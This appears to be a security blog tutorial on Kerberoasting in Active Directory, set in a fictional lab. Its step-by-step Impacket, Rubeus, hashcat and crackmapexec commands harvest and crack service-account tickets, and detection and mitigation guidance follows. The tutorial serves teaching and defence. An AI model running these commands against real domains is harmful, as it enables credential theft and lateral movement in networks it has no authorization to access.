---
title: "Kerberoasting — Harvesting Service Account Credentials in Active Directory"
date: 2026-12-29
description: "How to request Kerberos service tickets (TGS) from accounts with an SPN and crack the RC4 hashes offline to recover service account passwords in Active Directory environments."
category: lateral
os: [windows]
difficulty: medium
mitre_tactic: TA0006
mitre_technique: T1558.003
tags: [kerberoasting, kerberos, active-directory, spn, impacket, hashcat]
status: published
lang: en
lang_original: pt
readingTime: 11
---

<div class="callout callout-danger">
  <div class="callout-title">☠ AUTHORIZED USE ONLY</div>
  <div class="callout-body">
    All content below is intended exclusively for your own lab environments or
    Red Team engagements with written authorization. Attacking third-party
    domains is a crime. Domains, IPs, SPNs and credentials here are fictional
    (EXEMPLO suffix) and belong to the 10.0.50.0/24 lab network.
  </div>
</div>

## What is Kerberoasting?

**Kerberoasting** is an **Active Directory** post-exploitation technique that recovers the passwords of **service accounts** without administrative privileges. All it takes is a valid domain account — any authenticated user.

The attack abuses a design feature of the **Kerberos** protocol: any authenticated user may request a **service ticket (TGS-REP)** for any account that has a **Service Principal Name (SPN)** registered. Part of that ticket is encrypted with the NTLM hash of the service account's password. Because validation only happens when the ticket is presented to the service, the attacker takes the encrypted material away for **offline cracking** — without generating suspicious authentication traffic against the target.

## Why does this work?

The relevant Kerberos flow is as follows:

1. The user already holds a **TGT** (Ticket Granting Ticket) after logon.
2. They ask the **KDC** (the Domain Controller) for a **TGS** for the desired SPN via a `TGS-REQ` message.
3. The KDC answers with a `TGS-REP` containing a portion encrypted with the **password hash of the service account** that owns the SPN.
4. Normally only the service could decrypt that part — but the attacker does not need to decrypt it online: they simply take it away for offline cracking.

Service accounts tend to have long yet **static, old, manually set** passwords, which makes them realistic dictionary-attack targets. Worse: if the DC accepts the legacy encryption type **RC4-HMAC (etype 23)**, the resulting hash is far faster to crack than AES.

## Lab Setup

| Component | Value (EXEMPLO) |
|---|---|
| Domain | `CORP.LOCAL` |
| Domain Controller | `10.0.50.10` (DC01) |
| Attack host (Kali) | `10.0.50.50` |
| Regular domain account | `jsilva.EXEMPLO` / `Verao2026!EXEMPLO` |
| Target service account | `svc_sql` (SPN `MSSQLSvc/db01.corp.local:1433`) |

> Build the lab with a Windows Server VM as the DC and one or two domain members. Create `svc_sql` with a deliberately weak password to validate the full flow.

## Step 1 — Enumerating SPNs

With any domain credential you can already list accounts that have an SPN. Using **Impacket GetUserSPNs**, from Kali:

```bash
# List every account with a registered SPN in the domain
GetUserSPNs.py CORP.LOCAL/jsilva:'Verao2026!EXEMPLO' -dc-ip 10.0.50.10

# Output (excerpt):
# ServicePrincipalName            Name     MemberOf           PasswordLastSet
# MSSQLSvc/db01.corp.local:1433   svc_sql  Domain Users       2023-04-12 09:11:03
# HTTP/intranet.corp.local        svc_web  Domain Users       2022-11-30 15:40:22
```

Internally this queries the DC's LDAP filtering by `servicePrincipalName=*`. It can also be done from within Windows, without external tools:

```powershell
# Native enumeration via setspn (no third-party binaries)
setspn -T CORP.LOCAL -Q */*
```

## Step 2 — Requesting and extracting the tickets

The `-request` flag makes Impacket request the TGS and return the hash in Hashcat format:

```bash
# Request the TGS and write the hashes to a file
GetUserSPNs.py CORP.LOCAL/jsilva:'Verao2026!EXEMPLO' \
  -dc-ip 10.0.50.10 \
  -request \
  -outputfile kerberoast_hashes.txt

# To focus on a single account:
GetUserSPNs.py CORP.LOCAL/jsilva:'Verao2026!EXEMPLO' \
  -dc-ip 10.0.50.10 \
  -request-user svc_sql
```

The extracted hash has the format `$krb5tgs$23$*...`, where `23` indicates **RC4-HMAC**:

```text
$krb5tgs$23$*svc_sql$CORP.LOCAL$MSSQLSvc/db01.corp.local:1433*$a1b2...EXEMPLO...9f
```

If you prefer to operate from inside the domain with PowerShell, the **Rubeus** tool does the same and lets you prioritize RC4:

```powershell
# Request tickets in RC4 only (easier to crack) and write to a file
Rubeus.exe kerberoast /rc4opsec /outfile:C:\temp\hashes.txt
```

## Step 3 — Offline cracking

All cracking happens on the attacker's machine, without touching the DC. Hashcat mode **13100** matches `Kerberos 5 TGS-REP etype 23`:

```bash
# Dictionary attack with rules
hashcat -m 13100 kerberoast_hashes.txt rockyou.txt -r rules/best64.rule

# Output on success:
# $krb5tgs$23$*svc_sql$...:Verao2026!EXEMPLO
```

For AES (`etype 17/18`), use modes **19600** (AES128) or **19700** (AES256) — cracking is orders of magnitude slower, which is why attackers prefer to force RC4.

## Step 4 — Using the recovered credential

With the service account's cleartext password, the attacker has access to the services under that SPN and can pivot laterally. If `svc_sql` belongs to privileged groups, the impact grows:

```bash
# Validate the recovered credential across the network
crackmapexec smb 10.0.50.0/24 -u svc_sql -p 'Verao2026!EXEMPLO'

# Check membership in sensitive groups
GetUserSPNs.py CORP.LOCAL/svc_sql:'Verao2026!EXEMPLO' -dc-ip 10.0.50.10
```

## Detection & Mitigation

Service accounts rarely request tickets for themselves in volume, so the Kerberoasting access pattern is detectable.

| Indicator | Event ID / Source | Description |
|---|---|---|
| Spike in TGS requests | 4769 | Many `TGS-REQ` from a single user in a short window |
| RC4 used in TGS | 4769 (`Ticket Encryption Type 0x17`) | Downgrade to RC4 in a domain that supports AES |
| SPN enumeration | 4662 / LDAP logs | Broad LDAP queries for `servicePrincipalName` |
| Service failure after rotation | 4625 / app logs | A rotated service account password breaks poorly mapped integrations |

Recommended fixes:

- **gMSA / dMSA** — use *Group Managed Service Accounts*, with 120+ character passwords rotated automatically by AD, infeasible to crack.
- **Disable RC4** — enforce AES via GPO (`msDS-SupportedEncryptionTypes`) and remove RC4 support in the domain.
- **Strong, long passwords** where gMSA is not possible (25+ random characters).
- **Least privilege** — never place service accounts in `Domain Admins`; audit orphaned SPNs.
- **Monitor Event ID 4769** with a focus on volume and the requested encryption type.

## Summary

| Item | Detail |
|---|---|
| Goal | Recover passwords of service accounts with an SPN |
| Prerequisite | A valid (non-privileged) domain account |
| MITRE technique | T1558.003 (Steal or Forge Kerberos Tickets: Kerberoasting) |
| Tools | GetUserSPNs.py (Impacket), Rubeus, Hashcat |
| Weakness exploited | TGS encrypted with the password hash + legacy RC4 |
| Primary mitigation | gMSA + disable RC4 + least privilege |

<div class="callout callout-danger">
  <div class="callout-title">☠ Legal Notice</div>
  <div class="callout-body">
    This material is educational and defense-oriented. Use it exclusively on
    systems you own or with formal written authorization. KBM Security is not
    responsible for any misuse of the techniques described here.
  </div>
</div>
